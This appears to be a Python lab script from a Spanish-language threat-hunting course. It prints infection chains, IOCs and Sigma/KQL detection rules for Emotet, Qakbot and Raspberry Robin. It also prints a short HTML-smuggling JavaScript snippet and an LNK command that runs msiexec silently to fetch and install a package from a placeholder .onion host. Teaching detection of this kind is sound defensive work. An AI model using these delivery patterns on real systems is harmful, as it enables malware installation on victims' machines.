#!/usr/bin/env python3
"""
═══════════════════════════════════════════════════════════════════════════════
LAB 04 — TROYANOS MODERNOS EN MEMORIA (2024-2025)
═══════════════════════════════════════════════════════════════════════════════

Perfilador interactivo de troyanos modernos que demuestra:
  - Emotet (Loader → Ransomware)
  - Qakbot/QBot (Banking → Loader)
  - Raspberry Robin (Worm → Loader)

Muestra el flujo completo de infección, técnicas de inyección,
y métodos de detección para cada familia.

Uso: python3 trojan_profiler.py [emotet|qakbot|raspberry|all]
═══════════════════════════════════════════════════════════════════════════════
"""

import sys
import time
import os

# Colores
RED = "\033[1;31m"
GREEN = "\033[1;32m"
YELLOW = "\033[1;33m"
BLUE = "\033[1;34m"
MAGENTA = "\033[1;35m"
CYAN = "\033[1;36m"
RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"


def slow_print(text, delay=0.02):
    """Imprime texto con efecto de escritura."""
    for char in text:
        sys.stdout.write(char)
        sys.stdout.flush()
        time.sleep(delay)
    print()


def print_banner():
    print(f"{CYAN}")
    print("╔══════════════════════════════════════════════════════════════════╗")
    print("║       TROJAN PROFILER — Análisis de Troyanos Modernos          ║")
    print("║       Familias: Emotet, Qakbot, Raspberry Robin                ║")
    print("║       MAR404 — Cacería de Amenazas (Threat Hunter)             ║")
    print("╚══════════════════════════════════════════════════════════════════╝")
    print(f"{RESET}\n")


def simulate_emotet():
    """Simula el flujo de infección de Emotet."""
    print(f"{BOLD}{'━' * 70}{RESET}")
    print(f"  {RED}EMOTET{RESET} — Loader → Ransomware Delivery")
    print(f"{BOLD}{'━' * 70}{RESET}\n")
    
    print(f"  {CYAN}Clasificación:{RESET}")
    print(f"    ├── Tipo: Loader / Dropper")
    print(f"    ├── Primera aparición: 2014 (banking trojan)")
    print(f"    ├── Evolución 2024-2025: Delivery-as-a-Service")
    print(f"    ├── Payload final: Cobalt Strike → Conti/LockBit/BlackCat")
    print(f"    └── MITRE ATT&CK: T1566.001, T1059.001, T1055.012, T1071.001\n")
    
    # Cadena de infección
    print(f"  {YELLOW}═══ CADENA DE INFECCIÓN ═══{RESET}\n")
    
    stages = [
        ("ENTREGA", "Email con adjunto .xlsm (macro maliciosa)", "T1566.001"),
        ("EJECUCIÓN", "Macro → PowerShell (encoded)", "T1059.001"),
        ("DOWNLOAD", "PowerShell descarga DLL de C2", "T1105"),
        ("CARGA", "rundll32.exe carga DLL maliciosa", "T1218.011"),
        ("INYECCIÓN", "Process Hollowing en svchost.exe", "T1055.012"),
        ("C2", "HTTPS con certificados auto-firmados", "T1071.001"),
        ("LATERAL", "Credential dumping + SMB spread", "T1003.001"),
        ("PAYLOAD", "Cobalt Strike beacon desplegado", "T1219"),
        ("IMPACTO", "Ransomware (Conti/LockBit) ejecutado", "T1486"),
    ]
    
    for i, (stage, desc, technique) in enumerate(stages, 1):
        color = GREEN if i <= 3 else YELLOW if i <= 6 else RED
        print(f"  {color}  [{i}] {stage:12s}{RESET} │ {desc}")
        print(f"       {'':12s} │ {DIM}MITRE: {technique}{RESET}")
        if i < len(stages):
            print(f"       {'':12s} ▼")
        time.sleep(0.3)
    
    print(f"\n  {CYAN}═══ INDICADORES DE COMPROMISO (IOCs) ═══{RESET}\n")
    print(f"  {GREEN}Red:{RESET}")
    print(f"    ├── C2 IPs: 185.148.168.0/24, 51.75.33.0/24")
    print(f"    ├── User-Agent: Mozilla/4.0 (compatible)")
    print(f"    ├── JA3: 72a589da586844d7f0818ce684948eea")
    print(f"    └── Cert CN: *.example.com (self-signed)\n")
    print(f"  {GREEN}Host:{RESET}")
    print(f"    ├── Proceso: rundll32.exe con DLL en %TEMP%")
    print(f"    ├── Registry: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")
    print(f"    ├── Mutex: Global\\M<hash>")
    print(f"    └── Archivo: C:\\Users\\*\\AppData\\Local\\<random>.dll\n")
    
    print(f"  {CYAN}═══ DETECCIÓN ═══{RESET}\n")
    print(f"  {GREEN}Sigma Rule:{RESET}")
    print(f"  ┌─────────────────────────────────────────────────────────────┐")
    print(f"  │ title: Emotet DLL Execution via Rundll32                    │")
    print(f"  │ logsource:                                                  │")
    print(f"  │   product: windows                                          │")
    print(f"  │   category: process_creation                                │")
    print(f"  │ detection:                                                  │")
    print(f"  │   selection:                                                │")
    print(f"  │     Image|endswith: '\\rundll32.exe'                         │")
    print(f"  │     CommandLine|contains:                                   │")
    print(f"  │       - '\\AppData\\Local\\'                                  │")
    print(f"  │       - ',DllRegisterServer'                                │")
    print(f"  │   condition: selection                                      │")
    print(f"  └─────────────────────────────────────────────────────────────┘\n")
    
    print(f"  {GREEN}KQL (Elastic/Sentinel):{RESET}")
    print(f"  ┌─────────────────────────────────────────────────────────────┐")
    print(f"  │ process where process.name == \"rundll32.exe\"                │")
    print(f"  │   and process.command_line : \"*AppData*Local*\"              │")
    print(f"  │   and process.command_line : \"*DllRegisterServer*\"          │")
    print(f"  └─────────────────────────────────────────────────────────────┘\n")


def simulate_qakbot():
    """Simula el flujo de infección de Qakbot."""
    print(f"\n{BOLD}{'━' * 70}{RESET}")
    print(f"  {RED}QAKBOT / QBOT{RESET} — Banking Trojan → Universal Loader")
    print(f"{BOLD}{'━' * 70}{RESET}\n")
    
    print(f"  {CYAN}Clasificación:{RESET}")
    print(f"    ├── Tipo: Banking Trojan / Loader")
    print(f"    ├── Primera aparición: 2008 (evolución continua)")
    print(f"    ├── Evolución 2024-2025: HTML Smuggling + ISO containers")
    print(f"    ├── Inyección: en wermgr.exe (Windows Error Reporting)")
    print(f"    └── MITRE ATT&CK: T1566.001, T1027.006, T1574.002, T1055\n")
    
    print(f"  {YELLOW}═══ CADENA DE INFECCIÓN (2024-2025) ═══{RESET}\n")
    
    stages = [
        ("ENTREGA", "Email → HTML Smuggling (JS descifra payload)", "T1566.001"),
        ("CONTAINER", "JS genera archivo .ISO montado automáticamente", "T1027.006"),
        ("EJECUCIÓN", "ISO contiene: .LNK → ejecuta .DLL oculta", "T1204.002"),
        ("SIDE-LOAD", "DLL Side-Loading via ejecutable legítimo", "T1574.002"),
        ("INYECCIÓN", "Inyección en wermgr.exe (Windows Error Reporting)", "T1055"),
        ("PERSISTENCIA", "Scheduled Task + DLL Side-Loading", "T1053.005"),
        ("RECON", "Credential theft + email harvesting", "T1003"),
        ("LATERAL", "Lateral movement via SMB + WMI", "T1021.002"),
    ]
    
    for i, (stage, desc, technique) in enumerate(stages, 1):
        color = GREEN if i <= 2 else YELLOW if i <= 5 else RED
        print(f"  {color}  [{i}] {stage:12s}{RESET} │ {desc}")
        print(f"       {'':12s} │ {DIM}MITRE: {technique}{RESET}")
        if i < len(stages):
            print(f"       {'':12s} ▼")
        time.sleep(0.3)
    
    print(f"\n  {CYAN}═══ TÉCNICA DESTACADA: HTML Smuggling ═══{RESET}\n")
    print(f"  ┌─────────────────────────────────────────────────────────────┐")
    print(f"  │ // Código JS embebido en HTML del email                     │")
    print(f"  │ var encoded = 'UEsDBBQAAAAI...'; // Base64 del ISO          │")
    print(f"  │ var decoded = atob(encoded);                                │")
    print(f"  │ var blob = new Blob([decoded]);                             │")
    print(f"  │ var url = URL.createObjectURL(blob);                        │")
    print(f"  │ // Auto-descarga el .ISO al abrir el HTML                   │")
    print(f"  │ document.getElementById('link').href = url;                 │")
    print(f"  │ document.getElementById('link').click();                    │")
    print(f"  └─────────────────────────────────────────────────────────────┘\n")
    
    print(f"  {RED}⚠ ¿Por qué es efectivo?{RESET}")
    print(f"    • El payload se construye en el navegador (no pasa por proxy)")
    print(f"    • El email no contiene archivos adjuntos sospechosos")
    print(f"    • Los ISOs se montan automáticamente en Windows 10/11")
    print(f"    • El .LNK dentro del ISO parece un documento legítimo\n")
    
    print(f"  {CYAN}═══ DETECCIÓN ═══{RESET}\n")
    print(f"  {GREEN}Sysmon Event ID 1 + 7:{RESET}")
    print(f"  ┌─────────────────────────────────────────────────────────────┐")
    print(f"  │ # Proceso wermgr.exe con conexiones de red inusuales        │")
    print(f"  │ EventID: 3 (Network Connection)                             │")
    print(f"  │ Image: C:\\Windows\\System32\\wermgr.exe                       │")
    print(f"  │ DestinationPort: 443                                        │")
    print(f"  │ → wermgr.exe NO debería hacer conexiones HTTPS              │")
    print(f"  └─────────────────────────────────────────────────────────────┘\n")


def simulate_raspberry_robin():
    """Simula el flujo de infección de Raspberry Robin."""
    print(f"\n{BOLD}{'━' * 70}{RESET}")
    print(f"  {RED}RASPBERRY ROBIN{RESET} — USB Worm → Universal Loader")
    print(f"{BOLD}{'━' * 70}{RESET}\n")
    
    print(f"  {CYAN}Clasificación:{RESET}")
    print(f"    ├── Tipo: Worm / Loader")
    print(f"    ├── Primera aparición: 2021")
    print(f"    ├── Vector: Dispositivos USB infectados")
    print(f"    ├── Evolución 2024-2025: Múltiples capas de packing")
    print(f"    └── MITRE ATT&CK: T1091, T1218.007, T1055, T1027.002\n")
    
    print(f"  {YELLOW}═══ CADENA DE INFECCIÓN ═══{RESET}\n")
    
    stages = [
        ("USB", "Dispositivo USB con .LNK malicioso", "T1091"),
        ("LNK", ".LNK ejecuta: msiexec /q /i http://C2/payload", "T1218.007"),
        ("DOWNLOAD", "msiexec descarga MSI con DLL empaquetada", "T1105"),
        ("UNPACK", "Múltiples capas de unpacking (4-5 layers)", "T1027.002"),
        ("INYECCIÓN", "Inyección en procesos del sistema", "T1055"),
        ("EVASIÓN", "Anti-VM + Anti-debug + Time checks", "T1497"),
        ("C2", "Comunicación via nodos TOR comprometidos", "T1090.003"),
        ("DELIVERY", "Entrega payloads: Cobalt Strike, IcedID, Clop", "T1105"),
    ]
    
    for i, (stage, desc, technique) in enumerate(stages, 1):
        color = GREEN if i <= 2 else YELLOW if i <= 5 else RED
        print(f"  {color}  [{i}] {stage:12s}{RESET} │ {desc}")
        print(f"       {'':12s} │ {DIM}MITRE: {technique}{RESET}")
        if i < len(stages):
            print(f"       {'':12s} ▼")
        time.sleep(0.3)
    
    print(f"\n  {CYAN}═══ TÉCNICA DESTACADA: Abuso de msiexec.exe ═══{RESET}\n")
    print(f"  ┌─────────────────────────────────────────────────────────────┐")
    print(f"  │ # Contenido del .LNK en el USB:                             │")
    print(f"  │ cmd.exe /c msiexec /q /i                                    │")
    print(f"  │   http://compromised-node.onion/pkg.msi                     │")
    print(f"  │                                                             │")
    print(f"  │ # ¿Por qué msiexec?                                         │")
    print(f"  │ • Es un binario legítimo de Windows (LOLBIN)                │")
    print(f"  │ • Puede descargar e instalar desde URL                      │")
    print(f"  │ • /q = silencioso (sin UI)                                  │")
    print(f"  │ • Bypasea muchos EDR que confían en msiexec                 │")
    print(f"  └─────────────────────────────────────────────────────────────┘\n")
    
    print(f"  {CYAN}═══ ANTI-ANÁLISIS ═══{RESET}\n")
    print(f"    ├── Check VM: Busca VMware/VBox drivers")
    print(f"    ├── Check Sandbox: Verifica resolución de pantalla")
    print(f"    ├── Time bomb: Solo ejecuta después de X minutos")
    print(f"    ├── Anti-debug: IsDebuggerPresent + NtQueryInformationProcess")
    print(f"    └── Packing: 4-5 capas de ofuscación (custom packers)\n")
    
    print(f"  {CYAN}═══ DETECCIÓN ═══{RESET}\n")
    print(f"  {GREEN}Sigma Rule:{RESET}")
    print(f"  ┌─────────────────────────────────────────────────────────────┐")
    print(f"  │ title: Raspberry Robin - MSIExec Download                   │")
    print(f"  │ logsource:                                                  │")
    print(f"  │   product: windows                                          │")
    print(f"  │   category: process_creation                                │")
    print(f"  │ detection:                                                  │")
    print(f"  │   selection:                                                │")
    print(f"  │     ParentImage|endswith: '\\cmd.exe'                        │")
    print(f"  │     Image|endswith: '\\msiexec.exe'                          │")
    print(f"  │     CommandLine|contains|all:                               │")
    print(f"  │       - '/q'                                                │")
    print(f"  │       - 'http'                                              │")
    print(f"  │   condition: selection                                      │")
    print(f"  └─────────────────────────────────────────────────────────────┘\n")


def main():
    print_banner()
    
    if len(sys.argv) < 2:
        target = "all"
    else:
        target = sys.argv[1].lower()
    
    if target in ("emotet", "all"):
        simulate_emotet()
    
    if target in ("qakbot", "qbot", "all"):
        simulate_qakbot()
    
    if target in ("raspberry", "robin", "raspberry_robin", "all"):
        simulate_raspberry_robin()
    
    if target == "all":
        print(f"\n{CYAN}{'═' * 70}{RESET}")
        print(f"  {BOLD}RESUMEN COMPARATIVO{RESET}")
        print(f"{CYAN}{'═' * 70}{RESET}\n")
        print(f"  ┌────────────────┬──────────────────┬──────────────────┬──────────────────┐")
        print(f"  │ Característica │ Emotet           │ Qakbot           │ Raspberry Robin  │")
        print(f"  ├────────────────┼──────────────────┼──────────────────┼──────────────────┤")
        print(f"  │ Vector         │ Email + Macro    │ HTML Smuggling   │ USB + LNK        │")
        print(f"  │ Inyección      │ Process Hollow   │ wermgr.exe       │ System procs     │")
        print(f"  │ Persistencia   │ Registry Run     │ Sched. Task      │ USB propagation  │")
        print(f"  │ C2             │ HTTPS (jitter)   │ HTTPS            │ TOR nodes        │")
        print(f"  │ Payload final  │ Ransomware       │ Cred. theft      │ Multiple loaders │")
        print(f"  │ Evasión        │ Polymorphic      │ ISO container    │ Multi-layer pack │")
        print(f"  └────────────────┴──────────────────┴──────────────────┴──────────────────┘\n")


if __name__ == '__main__':
    main()
